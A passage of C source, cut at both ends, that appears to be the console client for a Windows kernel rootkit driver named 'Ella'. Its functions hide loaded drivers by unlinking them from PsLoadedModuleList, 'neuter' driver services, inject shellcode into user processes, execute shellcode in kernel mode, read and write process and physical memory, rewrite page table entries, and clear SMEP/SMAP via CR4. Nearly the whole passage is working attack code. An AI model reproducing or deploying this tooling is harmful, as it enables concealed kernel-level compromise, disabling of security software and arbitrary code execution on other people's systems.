    printf("Service name to neuter: "); ReadLine(nameA, sizeof(nameA));
    MultiByteToWideChar(CP_ACP, 0, nameA, -1, r.Name, DRV_NAME_LEN);
    DWORD bytes = 0;
    if (DeviceIoControl(g_driverDev, IOCTL_DRV_NEUTER, &r, sizeof(r), NULL, 0, &bytes, NULL)) printf("Neuter OK\n");
    else printf("Neuter failed: %lu\n", GetLastError());
}


void DriversMenu(void) {
    system("cls");
    for (;;) {
        printf("=== Drivers ===\n");
        printf("  [1] List drivers\n");
        printf("  [2] Load driver\n");
        printf("  [3] Unload driver\n");
        printf("  [4] Neuter driver\n");
        printf("  [5] Hide driver (Unlink)\n");
        printf("  [B] Back\n> ");
        char choice = ReadChar();
        switch (choice) {
        case '1': DriversList();    break;
        case '2': DriversLoad();    break;
        case '3': DriversUnload();  break;
        case '4': DriversNeuter();  break;
        case '5': DriversHide();    break;
        case 'B': case 'b': return;
        default: break;
        }
        system("pause"); system("cls");
    }

}



static BOOL EllaOpen(void) {
    if (g_driverDev != INVALID_HANDLE_VALUE) return TRUE;
    g_driverDev = CreateFileW(L"\\\\.\\Ella",
        GENERIC_READ | GENERIC_WRITE,
        0, NULL, OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL, NULL);
    if (g_driverDev == INVALID_HANDLE_VALUE) {
        printf("[-] open \\\\.\\Ella failed: %lu\n", GetLastError());
        return FALSE;
    }
    return TRUE;
}

static void EllaClose(void) {
    if (g_driverDev != INVALID_HANDLE_VALUE) {
        CloseHandle(g_driverDev);
        g_driverDev = INVALID_HANDLE_VALUE;
    }
}

void DriversHide(void) {
    if (!EllaOpen()) return;

    HIDE_DRV_REQ req = { 0 };
    char nameA[128];

    printf("Driver Name to hide: ");
    ReadLine(nameA, sizeof(nameA));
    TrimStr(nameA);
    if (!nameA[0]) return;

    MultiByteToWideChar(CP_ACP, 0, nameA, -1,
        req.DriverName, _countof(req.DriverName));

    DWORD bytes = 0;
    BOOL ok = DeviceIoControl(g_driverDev, IOCTL_HIDE_DRIVER,
        &req, sizeof(req), NULL, 0, &bytes, NULL);
    if (ok) {
        printf("\n[+] '%s' unlinked from PsLoadedModuleList.\n", nameA);
        return;
    }

    DWORD err = GetLastError();

    if (err == STATUS_ELLA_ALREADY_HIDDEN) {
        printf("\n[i] '%s' is already hidden.\n", nameA);
        return;
    }

    if (err == STATUS_ELLA_LOCK_UNAVAILABLE) {
        printf("\n[!] PsLoadedModuleResource could not be resolved.\n");
        printf("[!] Forcing may BSOD. Force unlink? [y/N]: ");
        char ans = ReadChar();
        printf("\n");
        if (ans != 'y' && ans != 'Y') { printf("[i] Cancelled.\n"); return; }
        req.ForceUnsafe = TRUE;
        bytes = 0;
        if (DeviceIoControl(g_driverDev, IOCTL_HIDE_DRIVER, &req, sizeof(req),
            NULL, 0, &bytes, NULL)) {
            printf("\n[+] Forced hide OK.\n");
        }
        else {
            DWORD e2 = GetLastError();
            if (e2 == STATUS_ELLA_ALREADY_HIDDEN)
                printf("\n[i] Already hidden.\n");
            else
                printf("\n[-] Force hide failed: 0x%08lX\n", e2);
        }
        return;
    }

    printf("\n[-] Hide failed: %lu\n", err);
}


/* ================================================================ */
/* Memory read/write helpers                                       */
/* ================================================================ */
static BOOLEAN EllaMemRead(HANDLE Pid, ULONG_PTR Address, PVOID Out, ULONG Size) {
    if (Size == 0 || Size > ELLA_MEM_MAX) return FALSE;
    size_t total = sizeof(MEM_REQ) + Size;
    PBYTE buf = (PBYTE)malloc(total);
    if (!buf) return FALSE;
    PMEM_REQ r = (PMEM_REQ)buf;
    DWORD bytes = 0;
    BOOL ok = DeviceIoControl(g_driverDev, IOCTL_MEM_READ, buf, (DWORD)total, buf, (DWORD)total, &bytes, NULL);
    if (ok && bytes >= sizeof(MEM_REQ)) {
        ULONG got = bytes - sizeof(MEM_REQ);
        if (got > Size) got = Size;
        memcpy(Out, buf + sizeof(MEM_REQ), got);
        if (got < Size) memset((PBYTE)Out + got, 0, Size - got);
        free(buf); return TRUE;
    }
    free(buf); return FALSE;
}
static BOOLEAN EllaMemWrite(HANDLE Pid, ULONG_PTR Address, const void* In, ULONG Size) {
    if (Size == 0 || Size > ELLA_MEM_MAX) return FALSE;
    size_t total = sizeof(MEM_REQ) + Size;
    PBYTE buf = (PBYTE)malloc(total);
    if (!buf) return FALSE;
    PMEM_REQ r = (PMEM_REQ)buf;


    DWORD bytes = 0;
    BOOL ok = DeviceIoControl(g_driverDev, IOCTL_MEM_WRITE, buf, (DWORD)total, NULL, 0, &bytes, NULL);
    free(buf); return ok != 0;
}
static BOOLEAN EllaMemReadEx(HANDLE Pid, ULONG_PTR Address, PVOID Out, SIZE_T Total) {
    PBYTE p = (PBYTE)Out; SIZE_T done = 0;
    while (done < Total) {
        ULONG chunk = (Total - done) > ELLA_MEM_MAX ? ELLA_MEM_MAX : (ULONG)(Total - done);
        if (!EllaMemRead(Pid, Address + done, p + done, chunk)) return FALSE;
        done += chunk;
    }
    return TRUE;
}
static BOOLEAN EllaMemWriteEx(HANDLE Pid, ULONG_PTR Address, const void* In, SIZE_T Total) {
    const PBYTE p = (const PBYTE)In; SIZE_T done = 0;
    while (done < Total) {
        ULONG chunk = (Total - done) > ELLA_MEM_MAX ? ELLA_MEM_MAX : (ULONG)(Total - done);
        if (!EllaMemWrite(Pid, Address + done, p + done, chunk)) return FALSE;
        done += chunk;
    }
    return TRUE;
}

/* ================================================================ */
/* Shellcode injection (user process)                              */
/* ================================================================ */
BOOL InjectShellcodeUser(DWORD pid, const char* binPath) {
    HANDLE h = CreateFileA(binPath, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) { printf("[-] open %s failed: %lu\n", binPath, GetLastError()); return FALSE; }
    LARGE_INTEGER sz; sz.QuadPart = 0;
    GetFileSizeEx(h, &sz);
    if (sz.QuadPart == 0 || sz.QuadPart > 0x100000) { CloseHandle(h); printf("[-] bad size\n"); return FALSE; }
    DWORD inSize = (DWORD)(sizeof(SHELLCODE_REQ) + sz.QuadPart);
    BYTE* in = (BYTE*)malloc(inSize);
    if (!in) { CloseHandle(h); return FALSE; }
    SHELLCODE_REQ* r = (SHELLCODE_REQ*)in;
    r->Pid = (HANDLE)(ULONG_PTR)pid;
    r->CodeLen = (ULONG)sz.QuadPart;
    r->Pad = 0;
    DWORD rd = 0;
    if (!ReadFile(h, in + sizeof(SHELLCODE_REQ), (DWORD)sz.QuadPart, &rd, NULL) || rd != sz.QuadPart) {
        printf("[-] read failed\n"); free(in); CloseHandle(h); return FALSE;
    }
    CloseHandle(h);
    DWORD ret = 0;
    BOOL ok = DeviceIoControl(g_driverDev, IOCTL_INJECT_SHELLCODE, in, inSize, NULL, 0, &ret, NULL);
    free(in);
    if (!ok) { printf("[-] shellcode inject failed: %lu\n", GetLastError()); return FALSE; }
    printf("[+] shellcode injected into pid %lu (%llu bytes)\n", pid, (unsigned long long)sz.QuadPart);
    return TRUE;
}

/* ================================================================ */
/* Kernel exec                                                     */
/* ================================================================ */
BOOL KernelExecShellcode(const char* binPath, DWORD attachPid) {
    HANDLE h = CreateFileA(binPath, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) { printf("[-] open %s failed: %lu\n", binPath, GetLastError()); return FALSE; }
    LARGE_INTEGER sz; sz.QuadPart = 0;
    GetFileSizeEx(h, &sz);
    if (sz.QuadPart == 0 || sz.QuadPart > 0x100000) { CloseHandle(h); printf("[-] bad size\n"); return FALSE; }
    DWORD inSize = (DWORD)(sizeof(KEXEC_REQ) + sz.QuadPart);
    BYTE* in = (BYTE*)malloc(inSize);
    if (!in) { CloseHandle(h); return FALSE; }
    KEXEC_REQ* r = (KEXEC_REQ*)in;
    r->CodeLen = (ULONG)sz.QuadPart;
    r->Flags = (attachPid ? 1u : 0u);
    r->Pid = (HANDLE)(ULONG_PTR)attachPid;
    r->Pad = 0;
    DWORD rd = 0;
    if (!ReadFile(h, in + sizeof(KEXEC_REQ), (DWORD)sz.QuadPart, &rd, NULL) || rd != sz.QuadPart) {
        printf("[-] read failed\n"); free(in); CloseHandle(h); return FALSE;
    }
    CloseHandle(h);
    DWORD ret = 0;
    BOOL ok = DeviceIoControl(g_driverDev, IOCTL_KERNEL_EXEC, in, inSize, NULL, 0, &ret, NULL);
    free(in);
    if (!ok) { printf("[-] kernel exec failed: %lu\n", GetLastError()); return FALSE; }
    printf("[+] shellcode executed in kernel (%llu bytes)\n", (unsigned long long)sz.QuadPart);
    return TRUE;
}



// =====================================================================
//  TEST MODE
// =====================================================================
#ifdef ELLA_TEST_MODE

static void RunTestMode(void) {
    printf("=== TEST MODE ===\n");
    HANDLE hDrv = CreateFileA(DRIVER_DEVICE, GENERIC_READ | GENERIC_WRITE,
        0, NULL, OPEN_EXISTING, 0, NULL);
    if (hDrv == INVALID_HANDLE_VALUE) {
        printf("[-] open device failed: %lu\n", GetLastError());
        return;
    }
    DWORD br = 0;
    DWORD myPid = GetCurrentProcessId();

    /* ------------------------------------------------------------------
     * TEST 1: user PTE read + idempotent write-back (safe)
     * ------------------------------------------------------------------ */
    printf("\n[TEST 1] User PTE read + idempotent write-back (safe)\n");
    {
        volatile LONG* marker = (volatile LONG*)VirtualAlloc(NULL, 0x1000,
            MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!marker) {
            printf("[-] VirtualAlloc failed: %lu\n", GetLastError());
        }
        else {
            *marker = 0xCAFEBABE;
            ULONG_PTR va = (ULONG_PTR)marker;

            PTE_REQ rq = { 0 }; PTE_RES rs = { 0 };
            rq.Pid = (HANDLE)(ULONG_PTR)myPid;
            rq.VirtualAddress = va;

            if (!DeviceIoControl(hDrv, IOCTL_PTE_READ, &rq, sizeof(rq),
                &rs, sizeof(rs), &br, NULL)) {
                printf("[-] READ ioctl failed (transport): %lu\n", GetLastError());
            }
            else if (!NT_SUCCESS(rs.Status)) {
                printf("[-] PTE walk failed: 0x%08X\n", rs.Status);
            }
            else if (!(rs.PteValue & 1)) {
                printf("[-] PTE not present (unexpected)\n");
            }
            else if (((rs.PteValue >> 12) & 0xFFFFFFFFFFULL) == 0) {
                printf("[-] PFN 0 (unexpected)\n");
            }
            else {
                printf("    read OK: PTE=0x%llX  PA=0x%llX\n",
                    (unsigned long long)rs.PteValue,
                    (unsigned long long)rs.PhysicalAddress);

                PTE_REQ wq = { 0 }; NTSTATUS final = 0;
                wq.Pid = (HANDLE)(ULONG_PTR)myPid;
                wq.VirtualAddress = va;
                wq.NewPteValue = rs.PteValue;   /* same value — PatchGuard-safe */

                if (!DeviceIoControl(hDrv, IOCTL_PTE_WRITE, &wq, sizeof(wq),
                    &final, sizeof(final), &br, NULL)) {
                    printf("[-] WRITE ioctl failed (transport): %lu\n", GetLastError());
                }
                else if (!NT_SUCCESS(final)) {
                    printf("[-] write-back failed: 0x%08X\n", final);
                }
                else {
                    PTE_RES rs2 = { 0 };
                    DeviceIoControl(hDrv, IOCTL_PTE_READ, &rq, sizeof(rq),
                        &rs2, sizeof(rs2), &br, NULL);
                    if (NT_SUCCESS(rs2.Status) && rs2.PteValue == rs.PteValue)
                        printf("[+] TEST 1 PASSED\n");
                    else
                        printf("[-] TEST 1 FAILED (re-read mismatch)\n");
                }
            }

            if (*marker == 0xCAFEBABE)
                printf("    marker intact (0x%lX)\n", (LONG)*marker);
            else
                printf("[-] marker CORRUPTED (0x%lX)\n", (LONG)*marker);

            VirtualFree((LPVOID)marker, 0, MEM_RELEASE);
        }
    }

    /* ------------------------------------------------------------------
     * TEST 2: user PTE map (remap B -> A's PFN, verify, restore)
     * ------------------------------------------------------------------ */
    printf("\n[TEST 2] User PTE map (remap B to A's PFN, then restore)\n");
    {
        volatile LONG* A = (volatile LONG*)VirtualAlloc(NULL, 0x1000,
            MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        volatile LONG* B = (volatile LONG*)VirtualAlloc(NULL, 0x1000,
            MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!A || !B) {
            printf("[-] VirtualAlloc failed: %lu\n", GetLastError());
        }
        else {
            *A = 0xAAAAAAAA; *B = 0xBBBBBBBB;

            PTE_REQ rq = { 0 }; PTE_RES rsA = { 0 }, rsB = { 0 };
            rq.Pid = (HANDLE)(ULONG_PTR)myPid;

            rq.VirtualAddress = (ULONG_PTR)A;
            DeviceIoControl(hDrv, IOCTL_PTE_READ, &rq, sizeof(rq),
                &rsA, sizeof(rsA), &br, NULL);
            rq.VirtualAddress = (ULONG_PTR)B;
            DeviceIoControl(hDrv, IOCTL_PTE_READ, &rq, sizeof(rq),
                &rsB, sizeof(rsB), &br, NULL);

            if (!NT_SUCCESS(rsA.Status) || !NT_SUCCESS(rsB.Status)) {
                printf("[-] PTE read failed for A/B\n");
            }
            else if (rsA.IsLargePage || rsB.IsLargePage) {
                printf("[-] Skipping: large page\n");
            }
            else {
                UINT64 remap = (rsA.PteValue & ~0xFFFULL) | (rsB.PteValue & 0xFFF);
                PTE_REQ wq = { 0 }; NTSTATUS final = 0;
                wq.Pid = (HANDLE)(ULONG_PTR)myPid;

                wq.VirtualAddress = (ULONG_PTR)B;
                wq.NewPteValue = remap;
                if (!DeviceIoControl(hDrv, IOCTL_PTE_WRITE, &wq, sizeof(wq),
                    &final, sizeof(final), &br, NULL)
                    || !NT_SUCCESS(final)) {
                    printf("[-] Remap write failed: 0x%08X\n", final);
                }
                else {
                    LONG v = *B;
                    if (v == 0xAAAAAAAA)
                        printf("[+] TEST 2 (map) PASSED: B now reads A's data\n");
                    else
                        printf("[-] TEST 2 FAILED: B reads 0x%lX (want 0xAAAAAAAA)\n", v);

                    /* Always restore — even if the check failed. */
                    wq.NewPteValue = rsB.PteValue;
                    DeviceIoControl(hDrv, IOCTL_PTE_WRITE, &wq, sizeof(wq),
                        &final, sizeof(final), &br, NULL);
                    if (*B == 0xBBBBBBBB)
                        printf("    restore OK\n");
                    else
                        printf("[-] RESTORE FAILED: B reads 0x%lX — REBOOT\n", (LONG)*B);
                }
            }
            VirtualFree((LPVOID)A, 0, MEM_RELEASE);
            VirtualFree((LPVOID)B, 0, MEM_RELEASE);
        }
    }

    /* ------------------------------------------------------------------
     * TEST 3: kernel PTE read + idempotent write-back
     * ------------------------------------------------------------------ */
    printf("\n[TEST 3] Kernel PTE read + idempotent write-back\n");
    printf("  Enter a kernel VA on a 4KB page (same-value write is PG-safe),\n");
    printf("  or blank to skip. A *different* PFN is NOT safe.\n");
    printf("  VA: ");
    {
        char line[64]; ReadLine(line, sizeof(line)); TrimStr(line);
        if (!line[0]) {
            printf("  skipped\n");
        }
        else {
            ULONG_PTR kva = (ULONG_PTR)_strtoui64(line, NULL, 16);
            if (kva < 0xFFFF800000000000ULL) {
                printf("[-] Not a kernel VA (need >= 0xFFFF800000000000)\n");
            }
            else {
                PTE_REQ rq = { 0 }; PTE_RES rs = { 0 };
                rq.Pid = (HANDLE)4;
                rq.VirtualAddress = kva;
                if (!DeviceIoControl(hDrv, IOCTL_PTE_READ, &rq, sizeof(rq),
                    &rs, sizeof(rs), &br, NULL)
                    || !NT_SUCCESS(rs.Status)) {
                    printf("[-] kernel read failed (transport or walk)\n");
                }
                else if (!(rs.PteValue & 1)) {
                    printf("[-] not present\n");
                }
                else if (rs.IsLargePage) {
                    printf("[-] large page — driver will refuse write\n");
                }
                else {
                    printf("    read OK: PTE=0x%llX  PA=0x%llX\n",
                        (unsigned long long)rs.PteValue,
                        (unsigned long long)rs.PhysicalAddress);

                    PTE_REQ wq = { 0 }; NTSTATUS final = 0;
                    wq.Pid = (HANDLE)4;
                    wq.VirtualAddress = kva;
                    wq.NewPteValue = rs.PteValue;
                    if (!DeviceIoControl(hDrv, IOCTL_PTE_WRITE, &wq, sizeof(wq),
                        &final, sizeof(final), &br, NULL)
                        || !NT_SUCCESS(final)) {
                        printf("[-] kernel write-back failed: 0x%08X\n", final);
                    }
                    else {
                        printf("[+] TEST 3 PASSED (same-value write-back)\n");
                    }
                }
            }
        }
    }

    CloseHandle(hDrv);
}

#endif // ELLA_TEST_MODE

static void PteEditFlow(HANDLE hDrv) {
    DWORD pid = 0;
    if (!PickProcess(&pid)) return;

    ULONG_PTR addr = 0;
    printf("\nAddress source:\n");
    printf("  [1] Pick from VAD map\n");
    printf("  [2] Type address manually\n> ");
    char src = ReadChar(); printf("\n");

    if (src == '1') {
        if (!PickAddressFromVad(hDrv, pid, &addr, NULL, NULL)) return;
    }
    else if (src == '2') {
        addr = (ULONG_PTR)ReadULLHex("Address (hex): ", 0);
    }
    else return;

    /* Read BEFORE */
    PTE_REQ rreq = { 0 };
    PTE_RES before = { 0 }, after = { 0 };
    DWORD br = 0;
    rreq.Pid = (HANDLE)(ULONG_PTR)pid;
    rreq.VirtualAddress = addr;

    if (!DeviceIoControl(hDrv, IOCTL_PTE_READ, &rreq, sizeof(rreq),
        &before, sizeof(before), &br, NULL)) {
        printf("[-] PTE read failed: %lu\n", GetLastError());
        return;
    }
    printf("\n--- BEFORE ---\n");
    PrintPteState("Current PTE", &before);

    if (before.IsLargePage) {
        printf("\n[!] Large-page entry (PDE). Not supported.\n");
        return;
    }

    printf("\nTarget protection:\n");
    printf("  [1] RWX   [2] R-X   [3] RW-   [4] R--   [5] --X   [6] ---\n");
    printf("  [7] Writable    [8] Read-only\n");
    printf("  [9] Executable  [A] NX\n");
    printf("  [B] Not-present [C] Present\n> ");
    char a = ReadChar(); printf("\n");

    PTE_ACTION action = ACTION_NONE;
    switch (a) {
    case '1': action = ACTION_RWX;       break;
    case '2': action = ACTION_RX;        break;
    case '3': action = ACTION_RW;        break;
    case '4': action = ACTION_R;         break;
    case '5': action = ACTION_X;         break;
    case '6': action = ACTION_NONE_ACCESS; break;
    case '7': action = ACTION_MAKE_WRITABLE;   break;
    case '8': action = ACTION_MAKE_READONLY;   break;
    case '9': action = ACTION_MAKE_EXECUTABLE; break;
    case 'A': case 'a': action = ACTION_MAKE_NX;          break;
    case 'B': case 'b': action = ACTION_MAKE_NOT_PRESENT; break;
    case 'C': case 'c': action = ACTION_MAKE_PRESENT;     break;
    default: return;
    }

    printf("\nApply \"%s\" to PID %lu @ 0x%llX? [y/N]: ",
        ActionToStr(action), pid, (unsigned long long)addr);
    char yn = ReadChar(); printf("\n");
    if (yn != 'y' && yn != 'Y') { printf("[i] cancelled\n"); return; }

    /* --- HVCI check before write --- */
    if (!ConfirmPteWriteAllowed(ActionToStr(action))) {
        printf("[i] cancelled due to HVCI warning\n");
        return;
    }

    PTE_REQ wreq = { 0 };
    wreq.Pid = (HANDLE)(ULONG_PTR)pid;
    wreq.VirtualAddress = addr;
    wreq.Flags = ActionToFlags(action);

    NTSTATUS st = 0;
    if (!DeviceIoControl(hDrv, IOCTL_PTE_WRITE, &wreq, sizeof(wreq),
        &st, sizeof(st), &br, NULL)) {
        printf("[-] IOCTL failed: %lu\n", GetLastError());
        return;
    }
    if (!NT_SUCCESS(st)) {
        if ((DWORD)st == STATUS_NOT_SUPPORTED_D)
            printf("[-] Driver refused (large page)\n");
        else
            printf("[-] PTE write failed: 0x%08X (HVCI?)\n", st);
        return;
    }

    /* Read AFTER */
    if (DeviceIoControl(hDrv, IOCTL_PTE_READ, &rreq, sizeof(rreq),
        &after, sizeof(after), &br, NULL)) {
        printf("\n--- AFTER ---\n");
        PrintPteState("New PTE", &after);
        if (after.PteValue == before.PteValue)
            printf("\n[!] PTE unchanged — target may have re-protected.\n");
        else
            printf("\n[+] Change applied and verified.\n");
    }
}

static void PteBatchFlow(HANDLE hDrv) {
    DWORD pid = 0;
    if (!PickProcess(&pid)) return;

    HANDLE pidH = (HANDLE)(ULONG_PTR)pid;
    DWORD outSize = sizeof(VAD_MAP_RES) + sizeof(VAD_ENTRY) * 1024;
    PVAD_MAP_RES res = (PVAD_MAP_RES)malloc(outSize);
    DWORD br = 0;
    if (!res || !DeviceIoControl(hDrv, IOCTL_GET_VAD_MAP, &pidH, sizeof(pidH),
        res, outSize, &br, NULL)) {
        printf("[-] VAD map failed\n"); free(res); return;
    }

    printf("\nFilter:\n");
    printf("  [1] Only writable   [2] Only executable\n");
    printf("  [3] Non-executable  [4] All\n> ");
    char f = ReadChar(); printf("\n");

    printf("\nAction:\n");
    printf("  [1] RWX  [2] R-X  [3] RW-  [4] R--  [5] NX\n> ");
    char a = ReadChar(); printf("\n");

    PTE_ACTION action = ACTION_NONE;
    switch (a) {
    case '1': action = ACTION_RWX; break;
    case '2': action = ACTION_RX;  break;
    case '3': action = ACTION_RW;  break;
    case '4': action = ACTION_R;   break;
    case '5': action = ACTION_MAKE_NX; break;
    default: free(res); return;
    }

    /* --- HVCI check once for the whole batch --- */
    if (!ConfirmPteWriteAllowed("the batch edit")) {
        printf("[i] cancelled\n"); free(res); return;
    }

    int ok = 0, fail = 0;
    for (ULONG i = 0; i < res->Count; i++) {
        VAD_ENTRY* e = &res->Entries[i];
        if (f == '1' && !e->Writable) continue;
        if (f == '2' && !e->Executable) continue;
        if (f == '3' && e->Executable) continue;

        PTE_REQ req = { 0 };
        req.Pid = (HANDLE)(ULONG_PTR)pid;
        req.VirtualAddress = e->BaseAddress;
        req.Flags = ActionToFlags(action);
        NTSTATUS st = 0; DWORD br2 = 0;
        if (DeviceIoControl(hDrv, IOCTL_PTE_WRITE, &req, sizeof(req),
            &st, sizeof(st), &br2, NULL) && NT_SUCCESS(st)) ok++;
        else fail++;
    }
    printf("\n[+] Applied %d, failed %d\n", ok, fail);
    free(res);
}


static void PhysReadFlow(HANDLE hDrv) {
    UINT64 pa = ReadULLHex("Physical address (hex): ", 0);
    UINT32 size = (UINT32)ReadULLHex("Size (max 0x1000): ", 0x100);
    if (size == 0 || size > PHYS_MAX_XFER) { printf("bad size\n"); return; }

    DWORD outSize = sizeof(PHYS_RES) + PHYS_MAX_XFER;
    PBYTE buf = (PBYTE)malloc(outSize);
    if (!buf) return;

    PHYS_REQ req = { 0 };
    req.PhysicalAddress = pa;
    req.Size = size;
    DWORD br = 0;

    if (!DeviceIoControl(hDrv, IOCTL_PHYS_READ, &req, sizeof(req),
        buf, outSize, &br, NULL)) {
        printf("[-] IOCTL failed: %lu\n", GetLastError());
        free(buf); return;
    }
    PHYS_RES* res = (PHYS_RES*)buf;
    if (!NT_SUCCESS(res->Status)) {
        printf("[-] read failed: 0x%08X\n", res->Status);
        free(buf); return;
    }
    printf("\n[+] %u bytes from PA 0x%llX\n", res->BytesTransferred, pa);
    PUCHAR data = buf + sizeof(PHYS_RES);
    for (UINT32 k = 0; k < res->BytesTransferred; k++) {
        if (k % 16 == 0) printf("\n%016llX  ", pa + k);
        printf("%02X ", data[k]);
    }
    printf("\n");
    free(buf);
}

static void PhysWriteFlow(HANDLE hDrv) {
    UINT64 pa = ReadULLHex("Physical address (hex): ", 0);
    char line[4096];
    printf("Hex bytes (space-separated): ");
    ReadLine(line, sizeof(line));
    PBYTE in = (PBYTE)calloc(PHYS_MAX_XFER, 1);
    if (!in) return;
    UINT32 n = 0;
    char* p = line;
    while (n < PHYS_MAX_XFER) {
        while (*p == ' ' || *p == '\t') p++;
        if (!*p || *p == '\n' || *p == '\r') break;
        char* end = NULL;
        unsigned long v = strtoul(p, &end, 16);
        if (end == p) break;
        in[n++] = (BYTE)(v & 0xFF); p = end;
    }
    if (n == 0) { printf("nothing\n"); free(in); return; }

    DWORD inSize = sizeof(PHYS_REQ) + n;
    PBYTE buf = (PBYTE)calloc(inSize, 1);
    if (!buf) { free(in); return; }
    PHYS_REQ* req = (PHYS_REQ*)buf;
    req->PhysicalAddress = pa;
    req->Size = n;
    memcpy(buf + sizeof(PHYS_REQ), in, n);

    DWORD br = 0;
    if (DeviceIoControl(hDrv, IOCTL_PHYS_WRITE, buf, inSize,
        NULL, 0, &br, NULL))
        printf("[+] wrote %u bytes to PA 0x%llX\n", n, pa);
    else
        printf("[-] write failed: %lu\n", GetLastError());
    free(buf); free(in);
}

static void Cr4ToggleFlow(HANDLE hDrv) {
    printf("  [1] Clear SMEP (bit 20)\n");
    printf("  [2] Clear SMAP (bit 21)\n");
    printf("  [3] Clear SMEP+SMAP\n");
    printf("  [4] Restore SMEP+SMAP\n> ");
    char a = ReadChar(); printf("\n");

    CR4_REQ req = { 0 };
    switch (a) {
    case '1': req.BitsToClear = (1ULL << 20); break;
    case '2': req.BitsToClear = (1ULL << 21); break;
    case '3': req.BitsToClear = (1ULL << 20) | (1ULL << 21); break;
    case '4': req.BitsToSet = (1ULL << 20) | (1ULL << 21); break;
    default: return;
    }

    /* HVCI warning */
    int hvci = CheckHvci();
    if (hvci == 1) {
        printf("\n[!] HVCI is ENABLED — CR4 writes will be blocked.\n");
        printf("    Continue? [y/N]: ");
        char x = ReadChar(); printf("\n");
        if (x != 'y' && x != 'Y') return;
    }

    NTSTATUS st = 0; DWORD br = 0;
    if (DeviceIoControl(hDrv, IOCTL_CR4_TOGGLE, &req, sizeof(req),
        &st, sizeof(st), &br, NULL)) {
        if (NT_SUCCESS(st)) printf("[+] CR4 updated\n");
        else printf("[-] CR4 write blocked: 0x%08X (HVCI?)\n", st);
    }
    else {
        printf("[-] IOCTL failed: %lu\n", GetLastError());
    }
}


// =====================================================================
//  MENU
// =====================================================================

void RunAutoMode(HANDLE hDrv) {
    AUTO_MODE_REQ req = { 0 };
    AUTO_MODE_RES res = { 0 };
    DWORD br = 0;

    printf("\n=== FULLY AUTOMATED DIAGNOSTIC ===\n");
    printf("This will test:\n");
    printf("  1. Kernel PTE Walk (PID 4 @ 0xFFFFF80000000000)\n");
    printf("  2. User PTE Walk   (PID %lu @ %p)\n", GetCurrentProcessId(), &RunAutoMode);
    printf("  3. Physical Write  (to the mapped pages)\n");
    printf("  4. Virtual PTE Write (to the PTE itself)\n\n");

    printf("Run diagnostic now? [y/N]: ");
    char c = ReadChar();
    printf("\n");

    if (c != 'y' && c != 'Y') {
        printf("[i] Cancelled.\n");
        return;
    }

    printf("[*] Running tests... (Check DebugView if the system hangs)\n\n");

    // ---------------------------------------------------------
    // TEST 1: Kernel Space
    // ---------------------------------------------------------
    printf("--- [TEST 1: KERNEL SPACE] ---\n");
    req.Pid = (HANDLE)4;
    req.VirtualAddress = 0xFFFFF80000000000ULL;

    if (DeviceIoControl(hDrv, IOCTL_PTE_AUTO_MODE, &req, sizeof(req),
        &res, sizeof(res), &br, NULL)) {

        printf("  WalkPTE     : 0x%08X\n", res.Status);
        if (NT_SUCCESS(res.Status)) {
            printf("    PTE Addr  : 0x%llX\n", (unsigned long long)res.PteAddress);
            printf("    PTE Value : 0x%llX\n", (unsigned long long)res.PteValue);
        }
        printf("  Phys Write  : 0x%08X (%s)\n", res.PhysWriteStatus, res.PhysWriteSuccess ? "OK" : "FAIL");
        printf("  Virt Write  : 0x%08X (%s)\n", res.VirtWriteStatus, res.VirtWriteSuccess ? "OK" : "FAIL");
    }
    else {
        printf("  [-] IOCTL failed: %lu\n", GetLastError());
    }

    // ---------------------------------------------------------
    // TEST 2: User Space
    // ---------------------------------------------------------
    printf("\n--- [TEST 2: USER SPACE] ---\n");
    req.Pid = (HANDLE)(ULONG_PTR)GetCurrentProcessId();
    req.VirtualAddress = (ULONG_PTR)&RunAutoMode;

    if (DeviceIoControl(hDrv, IOCTL_PTE_AUTO_MODE, &req, sizeof(req),
        &res, sizeof(res), &br, NULL)) {

        printf("  WalkPTE     : 0x%08X\n", res.Status);
        if (NT_SUCCESS(res.Status)) {
            printf("    PTE Addr  : 0x%llX\n", (unsigned long long)res.PteAddress);
            printf("    PTE Value : 0x%llX\n", (unsigned long long)res.PteValue);
        }
        printf("  Phys Write  : 0x%08X (%s)\n", res.PhysWriteStatus, res.PhysWriteSuccess ? "OK" : "FAIL");
        printf("  Virt Write  : 0x%08X (%s)\n", res.VirtWriteStatus, res.VirtWriteSuccess ? "OK" : "FAIL");
    }
    else {
        printf("  [-] IOCTL failed: %lu\n", GetLastError());
    }

    printf("\n[+] Diagnostic complete.\n");
}

void RWXMenu(void) {
    system("cls");
    for (;;) {
        printf("=== USER / KERNEL R/W/X ===\n");
        printf("  [1] Read\n");
        printf("  [2] Write\n");
        printf("  [3] Execute\n");
        printf("  [4] Page Table Entry Read\n");
        printf("  [5] Page Table Entry Write\n");
        printf("  [6] PTE Map / Module Lookup\n");
        printf("  [7] List Memory Map\n");
        printf("  [8] Physical Read\n");
        printf("  [9] Physical Write\n");
        printf("  [A] CR4 Toggle\n");
        printf("  [C] Auto Mode Diagnostic (PTE + Phys R/W)\n");
        printf("  [B] Back\n");

        char choice = ReadChar();
        if (choice == 'B' || choice == 'b') return;

#ifdef ELLA_TEST_MODE
        if (choice == 'T' || choice == 't') {
            RunTestMode();
            system("pause"); system("cls"); continue;
        }
#endif

        /* --------------------------------------------------------------
         * [1]/[2] Read / Write
         * -------------------------------------------------------------- */
        if (choice == '1' || choice == '2') {
            TARGET_LIST tg;
            if (!TargetSetPrompt(&tg)) { system("pause"); system("cls"); continue; }
            unsigned long long addr = ReadULLHex("Address (hex): ", 0);
            unsigned long long size = ReadULLHex("Size (hex): ", 0);
            if (size == 0 || size > 0x10000000) {
                printf("bad size\n"); TL_Free(&tg);
                system("pause"); system("cls"); continue;
            }

            if (choice == '1') {
                PBYTE out = (PBYTE)malloc((size_t)size);
                if (!out) {
                    printf("oom\n"); TL_Free(&tg);
                    system("pause"); system("cls"); continue;
                }
                for (size_t i = 0; i < tg.n; i++) {
                    DWORD pid = tg.v[i].pid;
                    printf("\n--- %lu %ls ---\n", pid, tg.v[i].name);
